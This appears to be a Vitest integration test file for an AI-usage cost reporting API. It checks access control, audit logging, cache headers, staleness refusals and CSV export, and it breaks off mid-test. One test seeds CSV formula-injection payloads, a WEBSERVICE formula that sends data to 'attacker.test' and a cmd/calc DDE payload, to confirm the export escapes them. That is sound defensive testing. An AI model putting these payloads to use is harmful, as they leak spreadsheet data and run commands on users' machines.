// @vitest-environment node
import { describe, it, expect, beforeAll, afterAll } from 'vitest'
import { startTestDb, stopTestDb, type TestDb } from '../helpers/db'
import { buildUsageRollup, rebuildUsageRollup } from '../helpers/usage-rollup'
import { injectTestSession } from '../../helpers/auth'
import { grantReportAccess } from '../helpers/report-access'
import {
  seedKnownOutcomeCompany,
  type KnownOutcomeIds,
} from '../helpers/known-outcome-fixture'
import { resetReportCache } from '../../../server/reporting/report-cache'
import { TEAMMATE_FRESHNESS_THRESHOLD_HOURS } from '../../../server/reporting/teammate-freshness'
import type { Session } from '../../../server/utils/auth'

import teammateReport from '../../../server/api/v1/reports/teammate/[id]/index.get'
import teammateExport from '../../../server/api/v1/reports/teammate/[id]/export.get'
import regionDrivers from '../../../server/api/v1/reports/region/drivers.get'
import ccDrill from '../../../server/api/v1/reports/cost-centres/[ccId].get'
import {
  teammateDrillTarget,
  type DrillGrants,
} from '../../../app/components/reporting/drill-contract'
import type { DriverRow } from '../../../shared/reports/types'

let t: TestDb
let ids: KnownOutcomeIds
let ccOwner = ''
let plainDev = ''
// why(rbac): grants are keyed on teammate id, not role; reusing ccOwner here would widen ownerSess()'s scope too.
let orgWideAdminId = ''

const MONTH = 'month=2026-05'

interface Headers {
  [k: string]: unknown
}

function ev(session: Session, query: string, params: Record<string, string>) {
  const url = '/x' + (query ? `?${query}` : '')
  const res: { _headers: Headers; statusCode: number } = { _headers: {}, statusCode: 200 }
  const e = {
    method: 'GET',
    path: url,
    context: { params },
    node: {
      req: {
        method: 'GET',
        url,
        socket: { remoteAddress: '127.0.0.1' },
        get headers() {
          return { host: 'localhost:3450', origin: 'http://localhost:3450' }
        },
      },
      res: {
        ...res,
        getHeader(k: string) {
          return res._headers[k.toLowerCase()]
        },
        setHeader(k: string, v: unknown) {
          res._headers[k.toLowerCase()] = v
        },
        removeHeader(k: string) {
          res._headers[k.toLowerCase()] = undefined
        },
        appendHeader() {},
        get headersSent() {
          return false
        },
      },
    },
  }
  injectTestSession(e as unknown as Parameters<typeof injectTestSession>[0], session)
  return { event: e as unknown as Parameters<typeof teammateReport>[0], headers: res._headers }
}

const sess = (teammateId: string, regionId: string, orgPath: string): Session =>
  ({
    teammateId,
    email: 'viewer@ko.test',
    displayName: 'Viewer',
    role: 'developer',
    regionId,
    orgPath,
    issuedAt: new Date().toISOString(),
  }) as unknown as Session

const ownerSess = () => sess(ccOwner, ids.regionApac, 'apac.cto')
const adminSess = (): Session =>
  ({
    ...sess(orgWideAdminId, ids.regionApac, 'apac.cto'),
    role: 'platform-admin',
  }) as unknown as Session
const plainSess = () => sess(plainDev, ids.regionApac, 'apac.cto')

async function call(session: Session, subject: string, query: string) {
  const { event, headers } = ev(session, query, { id: subject })
  const body = (await teammateReport(event)) as unknown as Record<string, unknown>
  return { body, headers }
}

async function expectForbidden(p: Promise<unknown>) {
  await expect(p).rejects.toMatchObject({ statusCode: 403 })
}

beforeAll(async () => {
  t = await startTestDb()
  process.env.DATABASE_URL = t.url
  ids = await seedKnownOutcomeCompany(t)

  await t.client`INSERT INTO teammate (entra_oid, email, display_name, region_id, org_unit_id, is_active)
    VALUES ('oid-ccowner', 'ccowner@ko.test', 'CC Owner', ${ids.regionApac}::uuid, ${ids.uApacCto}::uuid, true)`
  const [o] = await t.client<
    { id: string }[]
  >`SELECT id::text AS id FROM teammate WHERE email='ccowner@ko.test'`
  ccOwner = o!.id
  await t.client`INSERT INTO cou_owner (org_unit_id, teammate_id)
    VALUES (${ids.uApacCto}::uuid, ${ccOwner}::uuid)`

  await t.client`INSERT INTO teammate (entra_oid, email, display_name, region_id, org_unit_id, is_active)
    VALUES ('oid-plaindev', 'plaindev@ko.test', 'Plain Dev', ${ids.regionApac}::uuid, ${ids.uApacCto}::uuid, true)`
  const [p] = await t.client<
    { id: string }[]
  >`SELECT id::text AS id FROM teammate WHERE email='plaindev@ko.test'`
  plainDev = p!.id

  await t.client`INSERT INTO teammate (entra_oid, email, display_name, region_id, org_unit_id, is_active)
    VALUES ('oid-orgwideadmin', 'orgwideadmin@ko.test', 'Org Wide Admin', ${ids.regionApac}::uuid, ${ids.uApacCto}::uuid, true)`
  const [a] = await t.client<
    { id: string }[]
  >`SELECT id::text AS id FROM teammate WHERE email='orgwideadmin@ko.test'`
  orgWideAdminId = a!.id
  await grantReportAccess(t.client, orgWideAdminId)
  await buildUsageRollup(t.db)
}, 180_000)

afterAll(async () => {
  await stopTestDb(t)
}, 60_000)

describe('T29 — the $100 row must not open a $350 page (C14)', () => {
  it('the apac.cto frame heads at 100, and 350 appears NOWHERE in the response', async () => {
    const { body } = await call(ownerSess(), ids.alice, `src=cc:${ids.uApacCto}&${MONTH}`)
    expect(body.headlineUsd).toBeCloseTo(100, 6)
    const json = JSON.stringify(body)
    expect(json).not.toContain('350.00')
    expect(json).not.toContain('250.00')
  })

  it('a request with NO src is a 400 — a drill with no frame IS a bare teammate_id', async () => {
    const { event } = ev(ownerSess(), MONTH, { id: ids.alice })
    await expect(teammateReport(event)).rejects.toMatchObject({ statusCode: 400 })
  })

  it('a src naming a scope the caller does not hold is a 403, never a fallback (D33)', async () => {
    const { event } = ev(ownerSess(), `src=cc:${ids.uApacDelivery}&${MONTH}`, { id: ids.alice })
    await expectForbidden(teammateReport(event))
  })
})

describe('T25 — scoped numerator, WHOLE-PROJECT denominators', () => {
  it('share is against the whole project over ALL members, so it is < 100%', async () => {
    await t.client`INSERT INTO cou_owner (org_unit_id, teammate_id)
      VALUES (${ids.uApacDelivery}::uuid, ${ccOwner}::uuid)`
    const { body } = await call(ownerSess(), ids.alice, `src=cc:${ids.uApacDelivery}&${MONTH}`)
    const rows = body.tokensheet as {
      project_code: string
      contribution_usd: string
      project_window_usd: string
      allocation_usd: string | null
      share_pct: number | null
    }[]
    const dx = rows.find((r) => r.project_code === 'PROJ-DELIVERYX')!
    expect(Number(dx.contribution_usd)).toBeCloseTo(250, 6)
    expect(Number(dx.project_window_usd)).toBeCloseTo(550, 6)
    expect(dx.share_pct).toBeCloseTo(250 / 550, 4)
    expect(dx.share_pct!).toBeLessThan(1)
    expect(Number(dx.allocation_usd)).toBeCloseTo(1000, 6)
    await t.client`DELETE FROM cou_owner WHERE org_unit_id = ${ids.uApacDelivery}::uuid`
  })

  it('the subject-scoped numerator still excludes rows homed outside the frame', async () => {
    const { body } = await call(ownerSess(), ids.alice, `src=cc:${ids.uApacCto}&${MONTH}`)
    const rows = body.tokensheet as { project_code: string; contribution_usd: string }[]
    expect(rows.map((r) => r.project_code)).toEqual(['PROJ-SCHOLARSHIP'])
    expect(Number(rows[0]!.contribution_usd)).toBeCloseTo(100, 6)
  })
})

describe('T28 — E3 contribution view: what is there, and what must NOT be', () => {
  it('carries identity, tokensheet, both mixes, worklist AND the chip operands', async () => {
    const { body } = await call(ownerSess(), ids.alice, `src=cc:${ids.uApacCto}&${MONTH}`)
    expect(body.subject).toMatchObject({ id: ids.alice })
    expect(Array.isArray(body.tokensheet)).toBe(true)
    expect(Array.isArray(body.surfaceMix)).toBe(true)
    expect(Array.isArray(body.provenanceMix)).toBe(true)
    expect(body.worklistPressure).toBeDefined()
    const meta = body.meta as { providerStates: unknown[]; coverage: unknown }
    expect(Array.isArray(meta.providerStates)).toBe(true)
    expect(meta.coverage).toBeDefined()
  })

  it('does NOT carry model, cache, insight or quota keys (ABSENT, not gapped)', async () => {
    const { body } = await call(ownerSess(), ids.alice, `src=cc:${ids.uApacCto}&${MONTH}`)
    const keys = JSON.stringify(Object.keys(body))
    for (const banned of ['model', 'cache', 'insight', 'quota', 'peer']) {
      expect(keys.toLowerCase()).not.toContain(banned)
    }
    const json = JSON.stringify(body).toLowerCase()
    expect(json).not.toContain('"cachehit')
    expect(json).not.toContain('"quota')
    expect(json).not.toContain('"insights')
  })

  it('the identity header carries NO email field — the drill is not a directory', async () => {
    const { body } = await call(ownerSess(), ids.alice, `src=cc:${ids.uApacCto}&${MONTH}`)
    expect(Object.keys(body.subject as object).sort()).toEqual([
      'cost_owning_unit',
      'display_name',
      'id',
      'practice',
      'region',
    ])
  })
})

describe('T31 — an in-frame row, with is_active a SEPARATE conjunct', () => {
  it('a viewer with NO people-scope grant is 403 even inside their own region', async () => {
    const { event } = ev(plainSess(), `src=cc:${ids.uApacCto}&${MONTH}`, { id: ids.alice })
    await expectForbidden(teammateReport(event))
  })

  it("a subject MOVED OUT is still drillable from their project's Business Unit", async () => {
    await t.client`UPDATE teammate SET org_unit_id = ${ids.uApacDelivery}::uuid WHERE id = ${ids.alice}::uuid`
    const { body } = await call(ownerSess(), ids.alice, `src=cc:${ids.uApacCto}&${MONTH}`)
    expect(body.headlineUsd).toBeCloseTo(100, 6)
    await t.client`UPDATE teammate SET org_unit_id = ${ids.uApacCto}::uuid WHERE id = ${ids.alice}::uuid`
  })

  it('a subject with NO in-scope rows in the window is 403 — same shape as no grant', async () => {
    const { event } = ev(ownerSess(), `src=cc:${ids.uApacCto}&${MONTH}`, { id: ids.carol })
    await expectForbidden(teammateReport(event))
    const { event: e2 } = ev(ownerSess(), `src=cc:${ids.uApacCto}&month=2026-01`, { id: ids.alice })
    await expectForbidden(teammateReport(e2))
  })

  it('an INACTIVE subject is 403 despite in-scope rows (is_active isolated)', async () => {
    await t.client`UPDATE teammate SET is_active = false WHERE id = ${ids.alice}::uuid`
    const { event } = ev(ownerSess(), `src=cc:${ids.uApacCto}&${MONTH}`, { id: ids.alice })
    await expectForbidden(teammateReport(event))
    await t.client`UPDATE teammate SET is_active = true WHERE id = ${ids.alice}::uuid`
    const { body } = await call(ownerSess(), ids.alice, `src=cc:${ids.uApacCto}&${MONTH}`)
    expect(body.headlineUsd).toBeCloseTo(100, 6)
  })
})

describe('T32 — read-audit on every request, and no-store on every response', () => {
  async function viewEvents(): Promise<number> {
    const [r] = await t.client<{ n: string }[]>`
      SELECT COUNT(*)::text AS n FROM audit_event
      WHERE event_type = 'report-teammate-viewed' AND subject_id = ${ids.alice}::uuid`
    return Number(r!.n)
  }

  it('TWO requests with ONE compute (server-cache hit) still write TWO audit rows', async () => {
    process.env.TOKENSCOPE_REPORT_CACHE_TTL_MS = '60000'
    resetReportCache()
    try {
      const before = await viewEvents()
      const q = `src=cc:${ids.uApacCto}&${MONTH}`
      const first = await call(ownerSess(), ids.alice, q)
      const second = await call(ownerSess(), ids.alice, q)
      expect(first.body.headlineUsd).toBeCloseTo(100, 6)
      expect(second.body.headlineUsd).toBeCloseTo(100, 6)
      expect(await viewEvents()).toBe(before + 2)
    } finally {
      delete process.env.TOKENSCOPE_REPORT_CACHE_TTL_MS
      resetReportCache()
    }
  })

  it('the PAGE response carries Cache-Control: no-store, cache enabled or not', async () => {
    const plain = await call(ownerSess(), ids.alice, `src=cc:${ids.uApacCto}&${MONTH}`)
    expect(plain.headers['cache-control']).toBe('no-store')

    process.env.TOKENSCOPE_REPORT_CACHE_TTL_MS = '60000'
    resetReportCache()
    try {
      const cached = await call(ownerSess(), ids.alice, `src=cc:${ids.uApacCto}&${MONTH}`)
      expect(cached.headers['cache-control']).toBe('no-store')
      expect(String(cached.headers['cache-control'])).not.toContain('max-age')
    } finally {
      delete process.env.TOKENSCOPE_REPORT_CACHE_TTL_MS
      resetReportCache()
    }
  })

  it('a real EXPORT response carries no-store and writes the EXPORT event, not the view one (r1-M1/r2-M1)', async () => {
    const [before] = await t.client<{ n: string }[]>`
      SELECT COUNT(*)::text AS n FROM audit_event
      WHERE event_type = 'report-teammate-export' AND subject_id = ${ids.alice}::uuid`
    const viewsBefore = await viewEvents()

    const { event, headers } = ev(ownerSess(), `src=cc:${ids.uApacCto}&${MONTH}`, { id: ids.alice })
    const csv = (await teammateExport(event)) as unknown as string
    expect(typeof csv).toBe('string')
    expect(csv).toContain('PROJ-SCHOLARSHIP')
    expect(headers['cache-control']).toBe('no-store')

    const [after] = await t.client<{ n: string }[]>`
      SELECT COUNT(*)::text AS n FROM audit_event
      WHERE event_type = 'report-teammate-export' AND subject_id = ${ids.alice}::uuid`
    expect(Number(after!.n)).toBe(Number(before!.n) + 1)
    expect(await viewEvents()).toBe(viewsBefore)
  })

  it('the audit payload carries IDS AND COUNTS ONLY — never a figure or a name', async () => {
    await call(ownerSess(), ids.alice, `src=cc:${ids.uApacCto}&${MONTH}`)
    const [row] = await t.client<{ payload: Record<string, unknown>; actor: string }[]>`
      SELECT payload, actor_teammate_id::text AS actor FROM audit_event
      WHERE event_type = 'report-teammate-viewed' AND subject_id = ${ids.alice}::uuid
      ORDER BY ts_recorded DESC LIMIT 1`
    expect(row!.actor).toBe(ccOwner)
    const json = JSON.stringify(row!.payload)
    expect(json).toContain(ids.uApacCto)
    const withoutIds = json.replace(/[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}/gi, '<id>')
    expect(withoutIds).not.toContain('100')
    expect(json).not.toContain('alice@ko.test')
    expect(json).not.toContain('PROJ-SCHOLARSHIP')
  })

  it('an export refused for staleness is 409 and still audited — no silent empty file', async () => {
    await seedStale()
    try {
      const { event } = ev(adminSess(), `src=across&${MONTH}`, { id: ids.alice })
      await expect(teammateExport(event)).rejects.toMatchObject({ statusCode: 409 })
      const [row] = await t.client<{ payload: { refused?: boolean } }[]>`
        SELECT payload FROM audit_event
        WHERE event_type = 'report-teammate-export' AND subject_id = ${ids.alice}::uuid
        ORDER BY ts_recorded DESC LIMIT 1`
      expect(row!.payload.refused).toBe(true)
    } finally {
      await clearStale()
    }
  })
})

async function seedGithubClock(ageHours: number) {
  await t.client`INSERT INTO provider_usage_fact
      (source, provider, teammate_id, date, tool, cost_type, cost_usd, pulled_at)
    VALUES ('github-api', 'github', ${ids.alice}::uuid, '2026-05-10'::date, 'copilot-cli',
            'ai-credit', 5, now() - (${ageHours}::text || ' hours')::interval)`
}
async function seedStale(ageHours = 26) {
  await seedGithubClock(ageHours)
}
async function clearStale() {
  await t.client`DELETE FROM provider_usage_fact`
}

describe('T33 — the staleness refusal', () => {
  const ACROSS = `src=across&${MONTH}`

  it('an OTel-ONLY frame never refuses — arm 1 needs no provider pull to be current', async () => {
    await seedStale(72)
    try {
      const { body } = await call(ownerSess(), ids.alice, `src=cc:${ids.uApacCto}&${MONTH}`)
      expect(body.refusal).toBeUndefined()
      expect(body.headlineUsd).toBeCloseTo(100, 6)
    } finally {
      await clearStale()
    }
  })

  it('a FRESH clock on a provider-fed row returns figures', async () => {
    await seedGithubClock(1)
    try {
      const { body } = await call(adminSess(), ids.alice, ACROSS)
      expect(body.refusal).toBeUndefined()
      expect(body.headlineUsd).toBeCloseTo(355, 6)
    } finally {
      await clearStale()
    }
  })

  it('a stale RELEVANT provider refuses, and the FIGURES are omitted (not caveated)', async () => {
    await seedStale()
    try {
      const { body } = await call(adminSess(), ids.alice, ACROSS)
      expect(body.refusal).toMatchObject({
        reason: 'coverage-stale',
        provider: 'github',
        threshold: TEAMMATE_FRESHNESS_THRESHOLD_HOURS,
      })
      expect(body.headlineUsd).toBeUndefined()
      expect(body.tokensheet).toBeUndefined()
      expect(JSON.stringify(body)).not.toContain('100.00')
    } finally {
      await clearStale()
    }
  })

  it('MIXED providers: a FRESH anthropic clock does not mask a STALE github one (r2-H1)', async () => {
    await seedStale()
    await t.client`INSERT INTO provider_usage_fact
        (source, provider, teammate_id, date, tool, cost_type, cost_usd, pulled_at)
      VALUES ('anthropic-api', 'anthropic', ${ids.alice}::uuid, '2026-05-05'::date, 'claude-code',
              'token', 100, now())`
    try {
      const { body } = await call(adminSess(), ids.alice, ACROSS)
      expect((body.refusal as { provider: string } | undefined)?.provider).toBe('github')
    } finally {
      await clearStale()
    }
  })

  it('a stale provider ABSENT from the subject’s in-scope window does NOT refuse', async () => {
    await seedStale(72)
    try {
      const { body } = await call(ownerSess(), ids.alice, `src=cc:${ids.uApacCto}&${MONTH}`)
      expect(body.refusal).toBeUndefined()
      expect(body.headlineUsd).toBeCloseTo(100, 6)
    } finally {
      await clearStale()
    }
  })

  it('WARM-CACHE FLIP: a cached 200 becomes a refusal on the very NEXT request (r1-H7)', async () => {
    process.env.TOKENSCOPE_REPORT_CACHE_TTL_MS = '60000'
    resetReportCache()
    await seedGithubClock(1)
    try {
      const q = ACROSS
      const warm = await call(adminSess(), ids.alice, q)
      expect(warm.body.refusal).toBeUndefined()
      expect(warm.body.headlineUsd).toBeDefined()

      await t.client`UPDATE provider_usage_fact SET pulled_at = now() - interval '26 hours'
        WHERE provider = 'github'`

      const next = await call(adminSess(), ids.alice, q)
      expect(next.body.refusal).toMatchObject({ reason: 'coverage-stale', provider: 'github' })
      expect(next.body.headlineUsd).toBeUndefined()

      await t.client`INSERT INTO provider_source_observation (kind, source, observed_at)
        SELECT DISTINCT 'transform', source, now() FROM provider_usage_fact WHERE provider = 'github'`
      const quiet = await call(adminSess(), ids.alice, q)
      expect(quiet.body.refusal).toBeUndefined()
      expect(quiet.body.headlineUsd).toBeDefined()
      await t.client`UPDATE provider_source_observation SET kind = 'pull'`
      expect((await call(adminSess(), ids.alice, q)).body.refusal).toMatchObject({ reason: 'coverage-stale' })
      await t.client`UPDATE provider_source_observation SET kind = 'transform', observed_at = now() - interval '26 hours'`
      expect((await call(adminSess(), ids.alice, q)).body.refusal).toMatchObject({ reason: 'coverage-stale', provider: 'github' })
      await t.client`DELETE FROM provider_source_observation`

      await t.client`UPDATE provider_usage_fact SET pulled_at = now() WHERE provider = 'github'`
      const healed = await call(adminSess(), ids.alice, q)
      expect(healed.body.refusal).toBeUndefined()
      expect(healed.body.headlineUsd).toBeDefined()
    } finally {
      delete process.env.TOKENSCOPE_REPORT_CACHE_TTL_MS
      resetReportCache()
      await clearStale()
    }
  })
})

async function seedSource(
  teammateId: string,
  source: string,
  ageHours: number,
  day = '2026-05-10',
) {
  await t.client`INSERT INTO provider_usage_fact
      (source, provider, teammate_id, date, tool, cost_type, cost_usd, pulled_at)
    VALUES (${source}, 'github', ${teammateId}::uuid, ${day}::date, 'copilot-cli',
            'ai-credit', 5, now() - (${ageHours}::text || ' hours')::interval)`
}

describe('r3-M3 — an unrelated organisation cannot vouch for the subject', () => {
  it('a FRESH foreign source does not mask the subject’s own 26 h-old one', async () => {
    await seedSource(ids.alice, 'copilot-consumption:enterprise-A', 26)
    await seedSource(ids.bob, 'copilot-consumption:enterprise-B', 1, '2026-05-11')
    try {
      const { body } = await call(adminSess(), ids.alice, `src=across&${MONTH}`)
      expect(body.refusal).toMatchObject({ reason: 'coverage-stale', provider: 'github' })
      expect(body.headlineUsd).toBeUndefined()
    } finally {
      await clearStale()
    }
  })

  it('…and the subject whose OWN source is fresh still gets figures', async () => {
    await seedSource(ids.alice, 'copilot-consumption:enterprise-A', 26)
    await seedSource(ids.bob, 'copilot-consumption:enterprise-B', 1, '2026-05-11')
    try {
      const { body } = await call(adminSess(), ids.bob, `src=across&${MONTH}`)
      expect(body.refusal).toBeUndefined()
      expect(body.headlineUsd).toBeDefined()
    } finally {
      await clearStale()
    }
  })

  it('ANY relevant source past the threshold refuses — a fresh sibling does not decide', async () => {
    await seedSource(ids.alice, 'copilot-consumption:enterprise-A', 26)
    await seedSource(ids.alice, 'copilot-consumption:enterprise-B', 1)
    try {
      const { body } = await call(adminSess(), ids.alice, `src=across&${MONTH}`)
      expect(body.refusal).toMatchObject({ reason: 'coverage-stale', provider: 'github' })
    } finally {
      await clearStale()
    }
  })
})

describe('r3-M5 — the no-project states are split, never one lump', () => {
  async function seedNoProjectStates() {
    const [inst] = await t.client<{ id: string }[]>`
      SELECT instance_id::text AS id FROM instance_attestation
       WHERE teammate_id = ${ids.bob}::uuid LIMIT 1`
    const ar = async (usd: number, activity: string | null, conv: string) => {
      await t.client`INSERT INTO attribution_record
          (instance_id, teammate_id, region_id, org_unit_id, cost_owning_unit_id, project_id,
           tool, model, token_type, tokens, cost_usd, fidelity_tier, cost_basis, ts_event,
           claude_session_id, activity)
        VALUES (${inst!.id}::uuid, ${ids.bob}::uuid, ${ids.regionApac}::uuid,
                ${ids.uApacDelivery}::uuid, ${ids.uApacDelivery}::uuid, NULL,
                'claude-code', 'claude-sonnet-4-6', 'input', 1000, ${usd}, 'tier-1',
                'estimated', '2026-05-12T00:00:00Z'::timestamptz, ${conv}, ${activity})`
    }
    await ar(3, null, 'r3m5-untagged')
    await ar(7, 'Research', 'r3m5-activity')
    await t.client`INSERT INTO actual_spend
        (teammate_id, date, tool, input_tokens, output_tokens, cost_usd, source, chargeback_exempt)
      VALUES (${ids.bob}::uuid, '2026-05-12'::date, 'claude-ai', 0, 0, 20,
              'anthropic-analytics-api', false)`
    await t.client`INSERT INTO provider_usage_fact
        (source, provider, teammate_id, date, tool, cost_type, cost_usd, pulled_at)
      VALUES ('anthropic-api', 'anthropic', ${ids.bob}::uuid, '2026-05-12'::date, 'claude-ai',
              'ai-credit', 20, now()),
             ('github-api', 'github', ${ids.bob}::uuid, '2026-05-11'::date, 'copilot-cli',
              'ai-credit', 10, now())`
  }
  async function clearNoProjectStates() {
    await t.client`DELETE FROM attribution_record WHERE claude_session_id LIKE 'r3m5-%'`
    await t.client`DELETE FROM actual_spend WHERE tool = 'claude-ai'`
    await t.client`DELETE FROM provider_usage_fact`
  }

  it('the worklist figure counts ONLY the money awaiting a decision', async () => {
    await seedNoProjectStates()
    try {
      const { body } = await call(adminSess(), ids.bob, `src=across&${MONTH}`)
      const w = body.worklistPressure as {
        untagged_usd: string
        untagged_days: number
        activity_tagged_usd: string
        untaggable_usd: string
      }
      expect(Number(w.untagged_usd)).toBeCloseTo(13, 6)
      expect(Number(w.activity_tagged_usd)).toBeCloseTo(7, 6)
      expect(Number(w.untaggable_usd)).toBeCloseTo(20, 6)
      expect(w.untagged_days).toBe(2)
    } finally {
      await clearNoProjectStates()
    }
  })

  it('the split still foots — no dollar leaves the headline by being reclassified', async () => {
    await seedNoProjectStates()
    try {
      const { body } = await call(adminSess(), ids.bob, `src=across&${MONTH}`)
      const w = body.worklistPressure as {
        untagged_usd: string
        activity_tagged_usd: string
        untaggable_usd: string
      }
      const tokensheet = body.tokensheet as { contribution_usd: string }[]
      const tagged = tokensheet.reduce((a, r) => a + Number(r.contribution_usd), 0)
      const noProject =
        Number(w.untagged_usd) + Number(w.activity_tagged_usd) + Number(w.untaggable_usd)
      expect(tagged + noProject).toBeCloseTo(body.headlineUsd as number, 6)
    } finally {
      await clearNoProjectStates()
    }
  })
})

describe('r3-H2 / r3-M2 — the CSV is a dataset, not a script', () => {
  it('a PROVISIONAL subject gets no file, in the same 403 the page speaks', async () => {
    await t.client`INSERT INTO teammate (entra_oid, email, display_name, region_id, org_unit_id, is_active, provisional)
      VALUES ('provisional:drill-shadow', 'claimed@ko.test', 'Claimed', ${ids.regionApac}::uuid,
              ${ids.uApacCto}::uuid, true, true)`
    const [s] = await t.client<{ id: string }[]>`
      SELECT id::text AS id FROM teammate WHERE entra_oid='provisional:drill-shadow'`
    const [inst] = await t.client<{ id: string }[]>`
      SELECT instance_id::text AS id FROM instance_attestation WHERE teammate_id=${ids.alice}::uuid LIMIT 1`
    await t.client`INSERT INTO attribution_record
        (instance_id, teammate_id, region_id, org_unit_id, cost_owning_unit_id, project_id,
         tool, model, token_type, tokens, cost_usd, fidelity_tier, cost_basis, ts_event,
         claude_session_id, identity_state)
      VALUES (${inst!.id}::uuid, ${s!.id}::uuid, ${ids.regionApac}::uuid, ${ids.uApacCto}::uuid,
              ${ids.uApacCto}::uuid, ${ids.projScholarship}::uuid, 'claude-code',
              'claude-sonnet-4-6', 'input', 1000, 42, 'tier-1', 'estimated',
              '2026-05-09T00:00:00Z'::timestamptz, 'r3h2-shadow', 'provisional')`
    try {
      await expectForbidden(
        teammateReport(ev(adminSess(), `src=across&${MONTH}`, { id: s!.id }).event),
      )
      await expectForbidden(
        teammateExport(ev(adminSess(), `src=across&${MONTH}`, { id: s!.id }).event),
      )
    } finally {
      await t.client`DELETE FROM attribution_record WHERE claude_session_id = 'r3h2-shadow'`
      await t.client`DELETE FROM teammate WHERE id = ${s!.id}::uuid`
    }
  })

  it('formula-bearing NAMES are exported as literals — in the stamp and in the rows', async () => {
    const evilProject = '=WEBSERVICE("https://attacker.test/?v="&ENCODEURL(B1))'
    const evilPerson = '@SUM(1+9)*cmd|\' /C calc\'!A0'
    await t.client`UPDATE project SET display_name = ${evilProject} WHERE id = ${ids.projScholarship}::uuid`
    await t.client`UPDATE teammate SET display_name = ${evilPerson} WHERE id = ${ids.alice}::uuid`
    try {
      const { event } = ev(ownerSess(), `src=cc:${ids.uApacCto}&${MONTH}`, { id: ids.alice })
      const csv = (await teammateExport(event)) as unknown as string
      expect(csv).toContain('"\'=WEBSERVICE')
      expect(csv).toContain("'@SUM(1+9)")
      for (const line of csv.split('\n')) {
        for (const cell of line.split(',')) {
          expect(/^[=+@\t\r]/.test(cell)).toBe(false)
        }
      }
      expect(csv).toContain('PROJ-SCHOLARSHIP')
    } finally {
      await t.client`UPDATE project SET display_name = 'Scholarship' WHERE id = ${ids.projScholarship}::uuid`
      await t.client`UPDATE teammate SET display_name = NULL WHERE id = ${ids.alice}::uuid`
    }
  })
})

describe('r4-H2 — the ranked teammate axes carry the provisional conjunct', () => {
  const GRANTED: DrillGrants = { teammate: 'people-scope', project: 'member-in-scope' }
  const SHADOW_USD = 42
  const SHADOW_KEPT_USD = 7
  const KO_MAY_TOTAL = 915
  let shadow = ''

  const drillDecision = (row: DriverRow, src: string) =>
    teammateDrillTarget(
      GRANTED,
      {
        id: row.key,
        isActive: row.dims?.teammate_active === 'true',
        isProvisional: row.dims?.teammate_provisional === 'true',
      },
      { src, month: '2026-05' },
    )

  beforeAll(async () => {
    await t.client`INSERT INTO teammate (entra_oid, email, display_name, region_id, org_unit_id, is_active, provisional)
      VALUES ('provisional:driver-shadow', 'claimed-driver@ko.test', 'Claimed Driver',
              ${ids.regionApac}::uuid, ${ids.uApacCto}::uuid, true, true)`
    const [s] = await t.client<{ id: string }[]>`
      SELECT id::text AS id FROM teammate WHERE entra_oid='provisional:driver-shadow'`
    shadow = s!.id
    const [inst] = await t.client<{ id: string }[]>`
      SELECT instance_id::text AS id FROM instance_attestation WHERE teammate_id=${ids.alice}::uuid LIMIT 1`
    await t.client`INSERT INTO attribution_record
        (instance_id, teammate_id, region_id, org_unit_id, cost_owning_unit_id, project_id,
         tool, model, token_type, tokens, cost_usd, fidelity_tier, cost_basis, ts_event,
         claude_session_id, identity_state)
      VALUES (${inst!.id}::uuid, ${shadow}::uuid, ${ids.regionApac}::uuid, ${ids.uApacCto}::uuid,
              ${ids.uApacCto}::uuid, ${ids.projScholarship}::uuid, 'claude-code',
              'claude-sonnet-4-6', 'input', 1000, ${SHADOW_USD}, 'tier-1', 'estimated',
              '2026-05-09T00:00:00Z'::timestamptz, 'r4h2-driver-shadow', 'provisional')`
    await t.client`INSERT INTO attribution_record
        (instance_id, teammate_id, region_id, org_unit_id, cost_owning_unit_id, project_id,
         tool, model, token_type, tokens, cost_usd, fidelity_tier, cost_basis, ts_event,
         claude_session_id, identity_state)
      VALUES (${inst!.id}::uuid, ${shadow}::uuid, ${ids.regionApac}::uuid, ${ids.uApacCto}::uuid,
              ${ids.uApacCto}::uuid, ${ids.projScholarship}::uuid, 'claude-code',
              'claude-sonnet-4-6', 'input', 1000, ${SHADOW_KEPT_USD}, 'tier-1', 'estimated',
              '2026-05-09T01:00:00Z'::timestamptz, 'r4h2-driver-shadow-kept', NULL)`
    await rebuildUsageRollup(t.db)
    resetReportCache()
  }, 60_000)

  afterAll(async () => {
    await t.client`DELETE FROM attribution_record
      WHERE claude_session_id IN ('r4h2-driver-shadow', 'r4h2-driver-shadow-kept')`
    await rebuildUsageRollup(t.db)
    await t.client`DELETE FROM teammate WHERE id = ${shadow}::uuid`
    resetReportCache()
  }, 60_000)

  it('whole-company axis: the shadow keeps its dollars and loses its link', async () => {
    const { event } = ev(adminSess(), `region=all&${MONTH}&axis=teammate`, {})
    const body = (await regionDrivers(event as unknown as Parameters<typeof regionDrivers>[0])) as
      unknown as { headlineUsd: number; rows: DriverRow[] }

    const row = body.rows.find((r) => r.key === shadow)!
    expect(row, 'the provisional subject must still be a row').toBeDefined()
    expect(row.usd).toBeCloseTo(SHADOW_KEPT_USD, 6)
    expect(body.rows.reduce((a, r) => a + r.usd, 0)).toBeCloseTo(body.headlineUsd, 6)
    expect(body.headlineUsd).toBeCloseTo(KO_MAY_TOTAL + SHADOW_KEPT_USD, 6)

    expect(row.dims?.teammate_provisional).toBe('true')
    expect(drillDecision(row, 'across')).toBeNull()

    const alice = body.rows.find((r) => r.key === ids.alice)!
    expect(alice.dims?.teammate_provisional).toBe('false')
    expect(drillDecision(alice, 'across')).toMatchObject({ kind: 'link' })
  })

  it('cost-centre burn drill: the same two answers, from the other producer', async () => {
    const { event } = ev(ownerSess(), `${MONTH}&axis=teammate`, { ccId: ids.uApacCto })
    const body = (await ccDrill(event as unknown as Parameters<typeof ccDrill>[0])) as unknown as {
      burnUsd: number
      headlineUsd: number
      rows: DriverRow[]
    }
    const row = body.rows.find((r) => r.key === shadow)!
    expect(row).toBeDefined()
    expect(row.usd).toBeCloseTo(SHADOW_KEPT_USD, 6)
    expect(body.headlineUsd).toBeCloseTo(100 + SHADOW_KEPT_USD, 6)
    expect(body.rows.reduce((a, r) => a + r.usd, 0)).toBeCloseTo(body.headlineUsd, 6)

    expect(row.dims?.teammate_provisional).toBe('true')
    expect(drillDecision(row, `cc:${ids.uApacCto}`)).toBeNull()
  })

  it('the closed door is the TRUTH: the destination really does 403', async () => {
    await expectForbidden(
      teammateReport(ev(adminSess(), `src=across&${MONTH}`, { id: shadow }).event),
    )
  })

  it('the $42 is left out by the rule, not missing: the base lane still holds it', async () => {
